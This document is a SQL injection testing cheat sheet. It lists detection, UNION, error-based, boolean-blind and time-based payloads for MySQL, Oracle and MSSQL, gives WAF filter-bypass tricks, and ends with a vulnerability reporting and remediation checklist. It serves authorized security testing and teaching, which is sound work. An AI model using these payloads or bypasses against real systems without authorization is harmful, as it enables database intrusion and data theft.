# SQL Injection Testing Cheat Sheet

## 1) Quick process (how to approach)

1. Identify injection point (GET/POST, headers, cookies, JSON body, etc.)
2. Determine context: numeric vs quoted string, in URL path, in header, in JSON, etc.
3. Test simple payloads to confirm: `'`, `"`, `)`, `--` and observe errors/behavior.
4. Find working technique (error, boolean, time, union) and enumerate columns if needed.
5. Fingerprint DBMS and version.
6. Extract data with least noisy method (prefer blind/time when necessary).



## 2) General tips & comment styles

* SQL comment styles by DBMS:

  * MySQL: `-- ` (two dashes **+ space**), `#`, %23, `/* ... */`
  * Oracle: `-- `, `/* ... */`
  * MSSQL: `-- `, `/* ... */`
* Terminate statements where needed with `;` (behavior may differ by driver).
* When injecting into numeric contexts, avoid quotes: e.g. `id=1 OR 1=1`.
* When injecting into string contexts, close the quote first: e.g. `name='admin' OR '1'='1' -- `.
* Use `ORDER BY` or `UNION SELECT` with increasing column counts to determine number of columns.
* Use `NULL` placeholders when using `UNION SELECT` to match types.



## 3) Quick detection payloads (generic)

* Basic single-quote test: `'?` or `'` appended to parameter
* Boolean tests:

  * `' OR '1'='1`
  * `' AND '1'='2` (should behave differently)
* Time-based tests:

  * MySQL: `' OR SLEEP(5)-- `
  * MSSQL: `' ; WAITFOR DELAY '00:00:05'-- `
  * Oracle: `' OR 1=(SELECT CASE WHEN (condition) THEN DBMS_LOCK.SLEEP(5) ELSE 1 END FROM DUAL)-- `
* Error-based tests: cause a type/conversion error or divide by zero to reveal DB error messages.



## 4) Column counting & `UNION` technique (universal)

1. Find number of columns:

   * `ORDER BY n` increasing `n` until an error: first error index = #columns + 1.
2. `UNION` method (match types):

   * `UNION SELECT NULL, NULL, 'abc' -- ` (replace `NULL` until one shows; string column will display).
3. Once you have a working `UNION`, identify and replace a visible column with a query to extract data.

Example:

```
?id=1 UNION SELECT NULL, user(), NULL --
```



## 5) Technique categories and examples

### Error-based

* Force the DB to return an error that leaks data (useful when verbose errors enabled).
* Example (MySQL): `ordernum=1 AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)`

### Boolean blind

* Use boolean expressions and observe true/false differences.
* String context example: `name='admin' AND SUBSTRING((SELECT database()),1,1)='a' -- `

### Time-based

* Force a delay when condition true; measure response time.
* MySQL: `id=1 AND (SELECT IF(SUBSTRING((SELECT database()),1,1)='a', SLEEP(5), 0)) -- `
* MSSQL: `id=1; IF (SUBSTRING((SELECT @@version),1,1)='M') WAITFOR DELAY '00:00:05'--`
* Oracle: `1 AND (CASE WHEN (SUBSTR((SELECT user FROM dual),1,1)='A') THEN DBMS_LOCK.SLEEP(5) ELSE 0 END) = 0` (may require privilege)



## 6) DBMS-specific snippets

### MySQL

* Common functions: `SLEEP(seconds)`, `BENCHMARK()`, `user()`, `database()`, `version()`
* Information schema useful tables:

  * `information_schema.tables`, `information_schema.columns`, `information_schema.users`
* Example fingerprints / tests:

  * Version: `' UNION SELECT @@version -- `
  * Current DB: `' UNION SELECT database() -- `
  * List tables: `UNION SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 1 -- `
* Time-based example:

  * `id=1 AND (SELECT IF((SELECT SUBSTR(user(),1,1)='r'), SLEEP(5), 0)) -- `

### Oracle

* Notes: Oracle uses `DUAL` for single-row selects. Functions: `USER`, `SYS_CONTEXT`, `V$VERSION` (requires privileges), `DBMS_LOCK.SLEEP(seconds)` often used for time-based tests but may require permission.
* Example fingerprinting:

  * Version/instance: `SELECT banner FROM v$version` (may require high privilege)
  * Current user: `SELECT user FROM dual` or `user` in inline queries.
* Simple boolean example:

  * `1' AND (SELECT CASE WHEN (SUBSTR((SELECT user FROM dual),1,1)='A') THEN 1 ELSE 0 END) = 1 FROM dual -- `
* Time-based (if DBMS_LOCK available):

  * `1' AND (SELECT CASE WHEN (SUBSTR((SELECT user FROM dual),1,1)='A') THEN DBMS_LOCK.SLEEP(5) ELSE 0 END FROM dual) = 0 -- `

### Microsoft SQL Server (MSSQL)

* Useful functions: `@@version`, `SYSTEM_USER`, `DB_NAME()`, `SUSER_SNAME()`
* Time-based: `WAITFOR DELAY '00:00:05'` or `WAITFOR TIME '...'`.
* Error-based: `convert(int, (select top 1 name from sysobjects))` may produce errors revealing data.
* Example fingerprinting:

  * Version: `'; SELECT @@version--`
  * List DBs: `'; SELECT name FROM master..sysdatabases--`
* Example time-based:

  * `id=1; IF (SUBSTRING((SELECT @@version),1,1)='M') WAITFOR DELAY '00:00:05'-- `



## 7) WAF / filter bypass quick checklist

* Try alternate comment styles: `-- `, `#`, `/* ... */`.
* Use encoding: URL-encode, double-encode, or use hex representation where applicable (e.g. `0x61646d696e` for `admin` in MySQL `UNHEX()` contexts).
* Break payloads across string concatenation (functions differ by DBMS):

  * MySQL: `CONCAT('a','b')`
  * MSSQL: `'a'+'b'`
  * Oracle: `'a' || 'b'`
* Use case variations and whitespace tricks: `UN/**/ION` , `SLE/**/EP(5)`
* Try boolean/time-based when error/union blocked.



## 8) Example workflow (short)

1. Test for basic injection: `id=1'` and look for errors or behavior changes.
2. Try boolean: `id=1 OR 1=1 -- ` and `id=1 AND 1=2 -- `.
3. If errors visible -> error-based extraction.
4. If union possible -> find column count (`ORDER BY n`), then `UNION SELECT` to extract `user()` / `@@version` / `database()`.
5. If blind only -> use time-based to extract characters (binary search on ASCII range speeds things up).
6. Use least noisy method to extract sensitive objects (tables, columns) and report clearly.



## 9) Reporting checklist

* Injection point and parameter
* Request & response evidence demonstrating vulnerability
* Type of SQLi (error/union/time/boolean)
* DBMS & version (if known)
* Proof-of-concept minimal payload (non-destructive)
* Recommended remediation (parameterized queries, stored procedures, ORM parameter binding, input validation, least-privilege DB accounts)


